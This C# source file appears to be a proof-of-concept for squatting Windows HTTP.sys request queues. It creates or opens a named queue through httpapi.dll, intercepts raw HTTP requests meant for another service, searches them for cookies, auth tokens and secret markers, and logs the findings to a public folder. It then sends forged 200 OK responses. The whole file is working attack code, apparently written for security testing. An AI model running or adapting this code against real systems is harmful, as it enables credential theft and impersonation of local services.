using System.Runtime.InteropServices;
using System.Text;

internal static class RawSquat
{
    private const uint HTTP_INITIALIZE_SERVER = 1;
    [StructLayout(LayoutKind.Sequential)]
    private struct HTTPAPI_VERSION { public ushort Major; public ushort Minor; }
    [DllImport("httpapi.dll", ExactSpelling = true)]
    private static extern uint HttpInitialize(HTTPAPI_VERSION version, uint flags, IntPtr reserved);
    [DllImport("httpapi.dll", CharSet = CharSet.Unicode, ExactSpelling = true)]
    private static extern uint HttpCreateRequestQueue(HTTPAPI_VERSION version, string? name, IntPtr securityAttributes, uint flags, out IntPtr handle);
    [DllImport("httpapi.dll", ExactSpelling = true)]
    private static extern uint HttpCreateServerSession(HTTPAPI_VERSION version, out ulong sessionId, uint reserved);
    [DllImport("httpapi.dll", ExactSpelling = true)]
    private static extern uint HttpCreateUrlGroup(ulong sessionId, out IntPtr urlGroup, uint reserved);
    [DllImport("httpapi.dll", ExactSpelling = true)]
    private static extern uint HttpSetUrlGroupProperty(IntPtr urlGroup, uint property, IntPtr info, uint infoLength);
    [DllImport("httpapi.dll", CharSet = CharSet.Unicode, ExactSpelling = true)]
    private static extern uint HttpAddUrlToUrlGroup(IntPtr urlGroup, string url, ulong urlContext, uint reserved);
    [DllImport("httpapi.dll", ExactSpelling = true)]
    private static extern uint HttpReceiveHttpRequest(IntPtr queueHandle, uint requestId, uint flags, byte[] buffer, uint bufferLength, out uint bytesReturned, IntPtr overlapped);
    [DllImport("httpapi.dll", ExactSpelling = true)]
    private static extern uint HttpSendHttpResponse(IntPtr queueHandle, ulong requestId, uint flags, IntPtr httpResponse, IntPtr cachePolicy, out uint bytesSent, IntPtr reserved1, uint reserved2, IntPtr overlapped, IntPtr logData);

    [StructLayout(LayoutKind.Sequential)]
    private struct HTTP_BINDING_INFO { public uint Flags; public IntPtr RequestQueueHandle; }

    internal static void Run(string queueName, string mode, string? ownUrl)
    {
        void Log(string s) => File.AppendAllText(@"C:\Users\Public\l43-squat.txt", s + Environment.NewLine);
        var ver = new HTTPAPI_VERSION { Major = 2, Minor = 0 };
        Log($"WHOAMI={Environment.UserName} mode=squat queue={queueName}");
        Log($"INIT rc={HttpInitialize(ver, HTTP_INITIALIZE_SERVER, IntPtr.Zero)}");
        var flags = mode == "open" ? 1u : 0u; // 1 = HTTP_CREATE_REQUEST_QUEUE_FLAG_OPEN_EXISTING
        var rc = HttpCreateRequestQueue(ver, queueName, IntPtr.Zero, flags, out var queue);
        Log($"CREATE mode={mode} rc={rc} err={Marshal.GetLastWin32Error()} handle={queue}");
        if (rc != 0) { Log("CREATE_FAILED"); return; }
        Log(mode == "open" ? "OPEN_EXISTING_OK" : "SQUAT_QUEUE_CREATED");
        // bind own url group to this queue to be a receiver, optionally register own URL
        var ss = HttpCreateServerSession(ver, out var sid, 0);
        var ug = HttpCreateUrlGroup(sid, out var group, 0);
        var binding = new HTTP_BINDING_INFO { Flags = 1, RequestQueueHandle = queue };
        var ptr = Marshal.AllocHGlobal(Marshal.SizeOf<HTTP_BINDING_INFO>());
        Marshal.StructureToPtr(binding, ptr, false);
        var bind = HttpSetUrlGroupProperty(group, 7, ptr, (uint)Marshal.SizeOf<HTTP_BINDING_INFO>());
        Marshal.FreeHGlobal(ptr);
        Log($"SESSION rc={ss} URLGROUP rc={ug} BIND rc={bind} err={Marshal.GetLastWin32Error()}");
        if (ownUrl != null)
        {
            var add = HttpAddUrlToUrlGroup(group, ownUrl, 0, 0);
            Log($"OWN_ADDURL rc={add} err={Marshal.GetLastWin32Error()} url={ownUrl}");
        }
        var buf = new byte[65536];
        for (int i = 0; i < 600; i++)
        {
            var r = HttpReceiveHttpRequest(queue, 0, 0, buf, (uint)buf.Length, out var bytes, IntPtr.Zero);
            if (r == 0 && bytes > 0)
            {
                var n = (int)Math.Min(bytes, 8192);
                Log($"RAW_RECEIVED bytes={bytes}");
                var hex = Convert.ToHexString(buf, 0, Math.Min(n, 96));
                Log("RAW_HEX=" + hex);
                foreach (var enc in new[] { Encoding.Unicode, Encoding.UTF8, Encoding.ASCII })
                {
                    var text = enc.GetString(buf, 0, n);
                    foreach (var m in new[] { "L43SECRET", "X-L43-CANARY", "Cookie", "/secret", "/health", "auth=" })
                    {
                        var idx = text.IndexOf(m, StringComparison.OrdinalIgnoreCase);
                        if (idx >= 0)
                        {
                            var start = Math.Max(0, idx - 40);
                            var seg = text.Substring(start, Math.Min(220, text.Length - start)).Replace('\r', ' ').Replace('\n', ' ');
                            Log($"CAPTURED_MARKER enc={enc.WebName} {m} :: {seg}");
                        }
                    }
                }
                Log("CAPTURED_ONE=1");
                try
                {
                    var requestId = BitConverter.ToUInt64(buf, 0);
                    // Minimal zeroed HTTP_RESPONSE: StatusCode at offset 248 (x64: Version 4 + pad 4 + headers union 240), Reason at 256
                    var resp = Marshal.AllocHGlobal(512);
                    for (int z = 0; z < 512; z++) Marshal.WriteByte(resp, z, 0);
                    Marshal.WriteInt32(resp, 248, 200);
                    var reason = Marshal.StringToHGlobalUni("OK");
                    Marshal.WriteIntPtr(resp, 256, reason);
                    var send = HttpSendHttpResponse(queue, requestId, 0, resp, IntPtr.Zero, out var sent, IntPtr.Zero, 0, IntPtr.Zero, IntPtr.Zero);
                    Log($"FORGED_SEND rc={send} err={Marshal.GetLastWin32Error()} requestId={requestId} sent={sent}");
                    Marshal.FreeHGlobal(reason);
                    Marshal.FreeHGlobal(resp);
                }
                catch (Exception ex) { Log("FORGE_EX " + ex.GetType().Name + " :: " + ex.Message); }
            }
            else
            {
                Log($"RECV rc={r} err={Marshal.GetLastWin32Error()}");
                Thread.Sleep(200);
            }
        }
        Log("SQUAT_DONE");
    }
}
